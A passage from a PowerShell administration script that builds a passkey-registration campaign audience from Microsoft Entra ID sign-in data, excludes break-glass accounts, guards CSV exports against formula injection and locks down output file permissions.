    # its full-width forms (U+FF1D, U+FF0B, U+FF0D, U+FF20) as well. That part is
    # precautionary: LibreOffice 24.2 was observed to evaluate only an unpadded "=", and
    # Excel's handling of padded or full-width triggers has not been verified. A value is
    # only ever prefixed, never altered, so nothing a reader needs is lost.
    #
    # Applied at export time only, so in-memory objects stay pristine for the HTML path,
    # which has its own encoding. Identical copies live in the sweep and the comparison
    # script; tests/Sanitization.Tests.ps1 keeps them identical.
    param([Parameter(ValueFromPipeline)][object]$InputObject)

    process {
        $triggers = @('=', '+', '-', '@', [char]0xFF1D, [char]0xFF0B, [char]0xFF0D, [char]0xFF20)
        $clone = [ordered]@{}
        foreach ($property in $InputObject.PSObject.Properties) {
            $value = $property.Value
            if ($value -is [string] -and $value.Length -gt 0) {
                $lead = $null
                foreach ($character in $value.ToCharArray()) {
                    if (-not ([char]::IsWhiteSpace($character) -or [char]::IsControl($character))) { $lead = $character; break }
                }
                $startsHidden = [char]::IsWhiteSpace($value[0]) -or [char]::IsControl($value[0])
                if ($value[0] -in $triggers -or $value[0] -in @([char]9, [char]10, [char]13) -or
                    ($startsHidden -and $null -ne $lead -and $lead -in $triggers)) {
                    $value = "'" + $value
                }
            }
            $clone[$property.Name] = $value
        }
        [PSCustomObject]$clone
    }
}

function Protect-OutputFile {
    # Every artefact this script writes is a targeting list: it names privileged accounts
    # and states which of them lack a phishing-resistant method. A new file takes its
    # permissions from where it lands -- on a shared reports folder that can mean everyone,
    # and on Linux or macOS it means whatever the umask allows, which on most distributions
    # leaves the file world-readable.
    #
    # Windows: break inheritance, then grant the file owner and local Administrators only.
    # Linux and macOS: 0600 for a file, 0700 for a directory. The API that sets it arrived
    # in .NET 7; every supported runtime (#Requires 7.4) has it.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$Directory
    )

    try {
        if ($IsWindows) {
            $acl = Get-Acl -LiteralPath $Path
            $acl.SetAccessRuleProtection($true, $false)   # break inheritance, drop inherited rules
            foreach ($existing in @($acl.Access)) { [void]$acl.RemoveAccessRule($existing) }

            $identities = @(
                [System.Security.Principal.WindowsIdentity]::GetCurrent().User
                (New-Object System.Security.Principal.SecurityIdentifier 'S-1-5-32-544')  # BUILTIN\Administrators
            )
            foreach ($identity in $identities) {
                $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
                    $identity, 'FullControl', 'Allow')))
            }
            Set-Acl -LiteralPath $Path -AclObject $acl
            return
        }

        # 0600 (384) for a file, 0700 (448) for a directory: a directory needs the execute
        # bit or its owner cannot open it, which would break the sweep rather than protect
        # it. File::SetUnixFileMode is the setter for both; there is no Directory:: form.
        $mode = [System.IO.UnixFileMode]$(if ($Directory) { 448 } else { 384 })
        [System.IO.File]::SetUnixFileMode($Path, $mode)
    }
    catch {
        # Network shares, FAT volumes, and some container filesystems reject permission
        # changes outright. Warn rather than fail: losing the report is worse than losing
        # the hardening, but the operator has to know which of the two they got.
        Write-Warning "Could not restrict permissions on $Path. Verify access controls manually. $($_.Exception.Message)"
    }
}

function Export-AssessmentCsv {
    # Single choke point for every CSV this script writes, so injection protection and
    # ACL hardening cannot be forgotten on a future export.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Data,
        [Parameter(Mandatory)][string]$Path,

        # Taken as a parameter rather than read out of the caller's scope. These file-writing
        # helpers are lifted into tests and into examples/New-ExampleOutput.ps1, where an
        # ambient read is a variable nobody can see being consulted -- and static analysis
        # flags it as dead in the caller, which is how it reached CI twice.
        [switch]$SkipAclHardening,

        # The column names to write when $Data is empty. Export-Csv takes its header from
        # the first object, so an empty collection produces a file containing nothing but a
        # byte-order mark -- which Import-Csv reads as zero rows with zero columns, and a
        # spreadsheet opens as blank. For the campaign list that is the wrong answer to the
        # best possible outcome: a tenant where nobody needs targeting should hand back an
        # empty list with the expected headers, not a file that looks like a failed run.
        #
        # Optional, so every existing caller keeps its current behaviour exactly.
        [string[]]$HeaderWhenEmpty = @()
    )

    # Prepared here rather than inside the writer, so the parameters are visibly used.
    if ($Data.Count -eq 0 -and $HeaderWhenEmpty.Count -gt 0) {
        # Quoted every field, matching what Export-Csv itself writes, so the header a
        # zero-row file carries is byte-identical to the header a one-row file carries.
        $header = (($HeaderWhenEmpty | ForEach-Object { '"' + ($_ -replace '"', '""') + '"' }) -join ',')
        $writeCsv = { param([string]$Destination) Set-Content -LiteralPath $Destination -Value $header -Encoding utf8BOM }
    }
    else {
        $guardedRows = @($Data | Protect-CsvInjection)
        $writeCsv = { param([string]$Destination) $guardedRows | Export-Csv -LiteralPath $Destination -NoTypeInformation -Encoding utf8BOM }
    }
    Write-ProtectedFile -TargetPath $Path -Writer $writeCsv -SkipAclHardening:$SkipAclHardening
}

# ---------------------------------------------------------------------------
# Execution
# ---------------------------------------------------------------------------

if (-not (Get-Module -ListAvailable -Name Microsoft.Graph.Authentication)) {
    throw 'Microsoft.Graph.Authentication is required. Install it with: Install-Module Microsoft.Graph.Authentication -Scope CurrentUser'
}
Import-Module Microsoft.Graph.Authentication -ErrorAction Stop

$runUtc = if ($PSBoundParameters.ContainsKey('Now')) { $Now.ToUniversalTime() } else { (Get-Date).ToUniversalTime() }
$cutoffUtc = $runUtc.AddDays(-$ActiveWithinDays)

$context = Connect-AudienceGraph -TenantId $TenantId

if (-not $OutputPath) {
    $baseDirectory = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
    $datedPath = Get-DefaultOutputPath -CustomerName $CustomerName -Account ([string](Get-PropertyValue $context 'Account')) `
        -TenantId $TenantId -TenantGuid ([string]$context.TenantId) -BaseDirectory $baseDirectory -RunDate $runUtc
    $OutputPath = [System.IO.Path]::ChangeExtension($datedPath, $null).TrimEnd('.') + '_CampaignAudience.csv'
}
$excludedPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_Excluded.csv'

# Break-glass accounts are resolved to object IDs first, and a name that does not resolve
# stops the run: matching on UPN text alone would let a typo leave the real account in.
$breakGlassIds = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
foreach ($upn in $BreakGlassUpn) {
    try {
        $account = Invoke-GraphGet -Uri "$script:GraphBase/users/$([uri]::EscapeDataString($upn))?`$select=id,userPrincipalName"
    }
    catch {
        throw "Break-glass account '$upn' could not be read ($($_.Exception.Message)). Check the spelling: an unresolved break-glass account would stay in the audience."
    }
    [void]$breakGlassIds.Add([string](Get-PropertyValue $account 'id'))
}
if ($BreakGlassUpn.Count -eq 0) {
    Write-Warning 'No -BreakGlassUpn given. If this tenant has emergency-access accounts, rerun with them: nothing else here can tell them from a person.'
}

Write-Host 'Reading users with sign-in activity...' -ForegroundColor Cyan
# signInActivity needs Entra ID P1/P2 and AuditLog.Read.All, and caps the page at 500. Unlike
# the assessment there is no fallback: without it "active" cannot be decided at all.
try {
    $users = @(Get-GraphCollection -Uri "$script:GraphBase/users?`$select=id,displayName,userPrincipalName,userType,accountEnabled,assignedLicenses,onPremisesSyncEnabled,signInActivity,identities,externalUserState&`$top=500")
}
catch {
    throw "Sign-in activity could not be read, so active users cannot be told from idle ones: $($_.Exception.Message). This needs Microsoft Entra ID P1 or P2 and AuditLog.Read.All."
}
if ($users.Count -eq 0) { throw 'No users were returned. Verify the signed-in account can read users (User.Read.All).' }

# A tenant where not one enabled member carries signInActivity is a read that did not work
# (licensing, a permission trimmed on the way), not a tenant where nobody signs in.
$enabledMembers = @($users | Where-Object { (Get-PropertyValue $_ 'accountEnabled') -eq $true -and (Get-PropertyValue $_ 'userType') -eq 'Member' })
if ($enabledMembers.Count -gt 0 -and @($enabledMembers | Where-Object { $null -ne (Get-PropertyValue $_ 'signInActivity') }).Count -eq 0) {
    throw 'No enabled member returned sign-in activity. That is a read that did not work, not a tenant nobody signs in to. Check the Entra ID P1/P2 license and the AuditLog.Read.All consent.'
}

foreach ($id in $breakGlassIds) {
    if (-not @($users | Where-Object { (Get-PropertyValue $_ 'id') -eq $id })) {
        throw "Break-glass account $id resolved but was not in the user list. Stopping rather than producing an audience that may contain it."
    }
}

Write-Host 'Reading the authentication methods registration report...' -ForegroundColor Cyan
# Context only: who already has a passkey and who still has a phone. The audience does not
# depend on it, so a refused read is reported on every row as (not read) rather than
# stopping the run -- and never shown as blank, which would read as "no passkey".
$registrationUnread = $false
$registrationById = @{}
try {
    foreach ($row in Get-GraphCollection -Uri "$script:GraphBase/reports/authenticationMethods/userRegistrationDetails?`$top=500") {
        $registrationById[[string](Get-PropertyValue $row 'id')] = $row
    }
}
catch {
    $registrationUnread = $true
    Write-Warning "The registration report could not be read, so PasskeyMethods and PhoneMethods read (not read): $($_.Exception.Message)"
}

$audience = [System.Collections.Generic.List[object]]::new()
$excluded = [System.Collections.Generic.List[object]]::new()
foreach ($user in $users) {
    $decision = Get-CampaignAudienceDecision -User $user -CutoffUtc $cutoffUtc -BreakGlassIds $breakGlassIds `
        -ExcludeUpn $ExcludeUpn -ExcludeUpnPattern $ExcludeUpnPattern
    $registration = if ($registrationUnread) { $null } else { $registrationById[[string](Get-PropertyValue $user 'id')] }
    $row = New-AudienceRow -User $user -Decision $decision -Registration $registration -RegistrationUnread:$registrationUnread
    if ($decision.Included) { $audience.Add($row) } else { $excluded.Add($row) }
}

$audienceRows = @($audience | Sort-Object UserPrincipalName)
$excludedRows = @($excluded | Sort-Object UserPrincipalName)

Export-AssessmentCsv -Data @($audienceRows | Select-Object $script:AudienceColumns) -Path $OutputPath `
    -HeaderWhenEmpty $script:AudienceColumns -SkipAclHardening:$SkipAclHardening
Export-AssessmentCsv -Data @($excludedRows | Select-Object $script:ExcludedColumns) -Path $excludedPath `
    -HeaderWhenEmpty $script:ExcludedColumns -SkipAclHardening:$SkipAclHardening

# Counted per reason across the excluded rows. One account can carry several reasons, so
# these add up to more than the excluded total; the total is the reconciling number.
$reasonCounts = [ordered]@{}
foreach ($row in $excludedRows) {
    foreach ($reason in ($row.ExclusionReasons -split '; ')) {
        $key = ($reason -replace '\s*\(.*\)$', '')
        $reasonCounts[$key] = 1 + [int]$reasonCounts[$key]
    }
}

$withPasskey = if ($registrationUnread) { $null } else { @($audienceRows | Where-Object { $_.PasskeyMethods -and $_.PasskeyMethods -ne $script:NoReportRowMarker }).Count }
$withPhone = if ($registrationUnread) { $null } else { @($audienceRows | Where-Object { $_.PhoneMethods -and $_.PhoneMethods -ne $script:NoReportRowMarker }).Count }
$nonInteractive = @($audienceRows | Where-Object { $_.InteractiveSignInInWindow -eq 'No' }).Count

Write-Host ''
Write-Host "Directory accounts read:  $($users.Count)"
Write-Host "Campaign audience:        $($audienceRows.Count)  (signed in within $ActiveWithinDays days)" -ForegroundColor Green
Write-Host "Excluded:                 $($excludedRows.Count)"
foreach ($key in $reasonCounts.Keys) { Write-Host ("  {0,-26} {1}" -f $key, $reasonCounts[$key]) }
if ($null -ne $withPasskey) {
    Write-Host "Audience with a passkey already: $withPasskey   still holding a phone method: $withPhone"
}
if ($nonInteractive -gt 0) {
    Write-Host "$nonInteractive audience account(s) had no interactive sign-in attempt in the window. Review them: an account that only signs in silently will never see the nudge, and may be a service account to exclude." -ForegroundColor Yellow
}
Write-Host "Audience: $OutputPath"
Write-Host "Excluded: $excludedPath"
Write-Host 'Next: preview the group and campaign with Set-EntraPasskeyCampaign.ps1 -AudiencePath <the audience file>.' -ForegroundColor Cyan

[PSCustomObject][ordered]@{
    TenantId                    = [string]$context.TenantId
    RunUtc                      = $runUtc
    ActiveWithinDays            = $ActiveWithinDays
    DirectoryAccounts           = $users.Count
    AudienceCount               = $audienceRows.Count
    ExcludedCount               = $excludedRows.Count
    ExclusionReasonCounts       = [PSCustomObject]$reasonCounts
    AudienceWithPasskey         = $withPasskey
    AudienceWithPhoneMethod     = $withPhone
    AudienceNonInteractiveOnly  = $nonInteractive
    BreakGlassExcluded          = $breakGlassIds.Count
    RegistrationReportRead      = (-not $registrationUnread)
    AudiencePath                = $OutputPath
    ExcludedPath                = $excludedPath
}
